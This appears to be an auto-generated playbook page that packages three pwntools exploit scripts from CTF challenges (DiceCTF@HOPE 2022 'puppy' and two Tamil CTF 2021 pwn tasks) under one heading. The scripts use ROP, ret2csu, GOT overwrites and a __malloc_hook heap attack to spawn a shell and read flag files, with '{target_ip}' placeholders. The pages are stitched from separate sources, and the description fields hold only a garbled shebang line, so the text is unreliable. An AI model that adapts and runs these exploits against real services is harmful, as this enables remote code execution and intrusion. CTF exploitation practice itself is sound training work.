# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FC4E08F766BA9489`
> Repository: nobodyisnobody/write-ups
> Original path: DiceCTF@HOPE.2022/pwn/puppy/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DiceCTF@HOPE.2022/pwn/puppy/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** DiceCTF@HOPE.2022
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python
- Docker

## Tools

python, pwntools, docker

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'error'

exe = ELF('./puppy_patched')
libc = ELF('./libc.so.6')
rop = ROP(exe)

host, port = "mc.ax", "31819"

if args.REMOTE or args.DOCKER:
  p = remote(host,port)
else:
  p = process(exe.path)

buff = exe.bss(0xa00)			# a buffer on bss+0xa00 around
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]
gadget_add = 0x000000000040111c # add dword ptr [rbp - 0x3d], ebx ; nop ; ret
set_csu = next(exe.search(asm('pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret'), executable = True))

def add_gadget(address, val):
  global gadget_add
  global set_csu
  return p64(set_csu)+p64(val & 0xffffffff)+p64(address+0x3d)+p64(0)*4+p64(gadget_add)

# write a string to memory with add gadget
def write_string(addr, data):
  data += '\x00'*(4-(len(data)%4))              # pad to a multiple of 4
  p = ''
  for i in range(len(data)>>2):
    p += add_gadget(addr+(i<<2), u32(data[(i<<2):(i<<2)+4]))
  return p

payload = 'A'*0x18
# write "sh" string to .bss
payload += write_string(buff, 'sh\x00')
# change gets got entry to system
payload += add_gadget(exe.got['gets'], libc.sym['system'] - libc.sym['gets'])
# call system("sh")
payload += p64(ret)+p64(pop_rdi)+p64(buff)+p64(exe.sym['gets'])
p.sendline(payload)
# dump flag.txt
p.sendline('cat flag.txt\x00')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'error'

exe = ELF('./chall2')
rop = ROP(exe)

host, port = "{target_ip}", "9004"

p = remote(host,port)

buff = exe.bss(0xa00)			# a buffer on bss+0xa00 around

pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
gadget_add = 0x0000000000401128 # add dword ptr [rbp - 0x3d], ebx ; nop dword ptr [rax + rax] ; ret
set_csu = next(exe.search(asm('pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret'), executable = True))
gadget_ret = rop.find_gadget(['ret'])[0]                # for alignement purpose
call_csu = next(exe.search(asm('mov rdx, r14; mov rsi, r13; mov edi, r12d')))

def add_gadget(gadget_csu, gadget_add, address, val):
  return p64(gadget_csu)+p64(val & 0xffffffff)+p64(address+0x3d)+p64(0)*4+p64(gadget_add)

def do_ret2csu(edi=0,rsi=0,rdx=0, func=0, rbx=0,rbp=0,r12=0,r13=0,r14=0,r15=0):
   global set_csu
   global call_csu
   return p64(set_csu)+p64(0)+p64(1)+p64(edi)+p64(rsi)+p64(rdx)+p64(func)+p64(call_csu)+p64(0)+p64(rbx)+p64(rbp)+p64(r12)+p64(r13)+p64(r14)+p64(r15)

offset = 0xfff442e0  # offset from read to system function in remote libc (found by secret black magic)
payload = 'A'*0x20+p64(0xdeadbeef)
payload += do_ret2csu(0,buff,8, exe.got['read'])
payload += add_gadget(set_csu, gadget_add, exe.got['read'], offset) + p64(pop_rdi) + p64(buff) + p64(exe.sym['read'])
payload = payload.ljust(0x200,'\x00')
p.send(payload)

p.sendline('/bin/sh\x00')

p.sendline('id;cat flag*')
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'error'

def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', filename]).decode().split(' ')]

exe = ELF('./cute_little_vulnerable_storage')
libc = ELF('./libc.so.6')

rop = ROP(exe)

host, port = "{target_ip}", "9005"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

buff = exe.bss(0xa00)			# a buffer on bss+0xa00 around
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
csu1 = 0x4006ca
csu2 = 0x4006b0
gadget1 = 0x00000000004006cd # pop rsp ; pop r13 ; pop r14 ; pop r15 ; ret

def add(size):
  p.sendlineafter('Exit\n\n','1')
  p.sendlineafter('size:', str(size))

def free(idx):
  p.sendlineafter('>>','2')
  p.sendlineafter('index:', str(idx))

def show(idx):
  p.sendlineafter('>>','4')
  p.sendlineafter('index:', str(idx))

def edit(idx, data):
  p.sendlineafter('>>','3')
  p.sendlineafter('index:', str(idx))
  p.sendafter('data:', data)

add(0xf8)  # 0
add(0x68)  # 1
add(0xf8)  # 2
add(0x20)  # 3

free(0)
free(1)
add(0x68)  # 4
edit(4, 'B'*0x68)

free(4)
add(0x68)  # 5
edit(5,b'B'*0x60+p64(0x170))

free(2)
add(0xf6)  # 6
edit(6, 'E'*0xf6)

show(5)
p.recvuntil('contents',drop=True)
leak = u64(p.recv(8))
print('leak = '+hex(leak))
libc.address = leak - 0x397b58
print('libc base = '+hex(libc.address))

free(6)
add(0xfe)  # 7
edit(7,'E'*0xf8+'\x70\x00\x00\x00\x00')

free(5)
free(7)
add(0x108) # 8
edit(8,b'F'*0xf8+p64(0x70)+p64(libc.symbols['__malloc_hook']-0x23))

add(0x68) # 9
add(0x68) # 10

onegadgets = one_gadget('libc.so.6', libc.address)
edit(10, b'A'*0x13+p64(libc.symbols['system']))

add(libc.symbols['system']+0x121f63)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `DiceCTF@HOPE.2022/pwn/puppy/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DiceCTF@HOPE.2022/pwn/puppy/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Tamil.CTF.2021/pwn/No.output/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Tamil.CTF.2021/pwn/Vuln.Storage/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
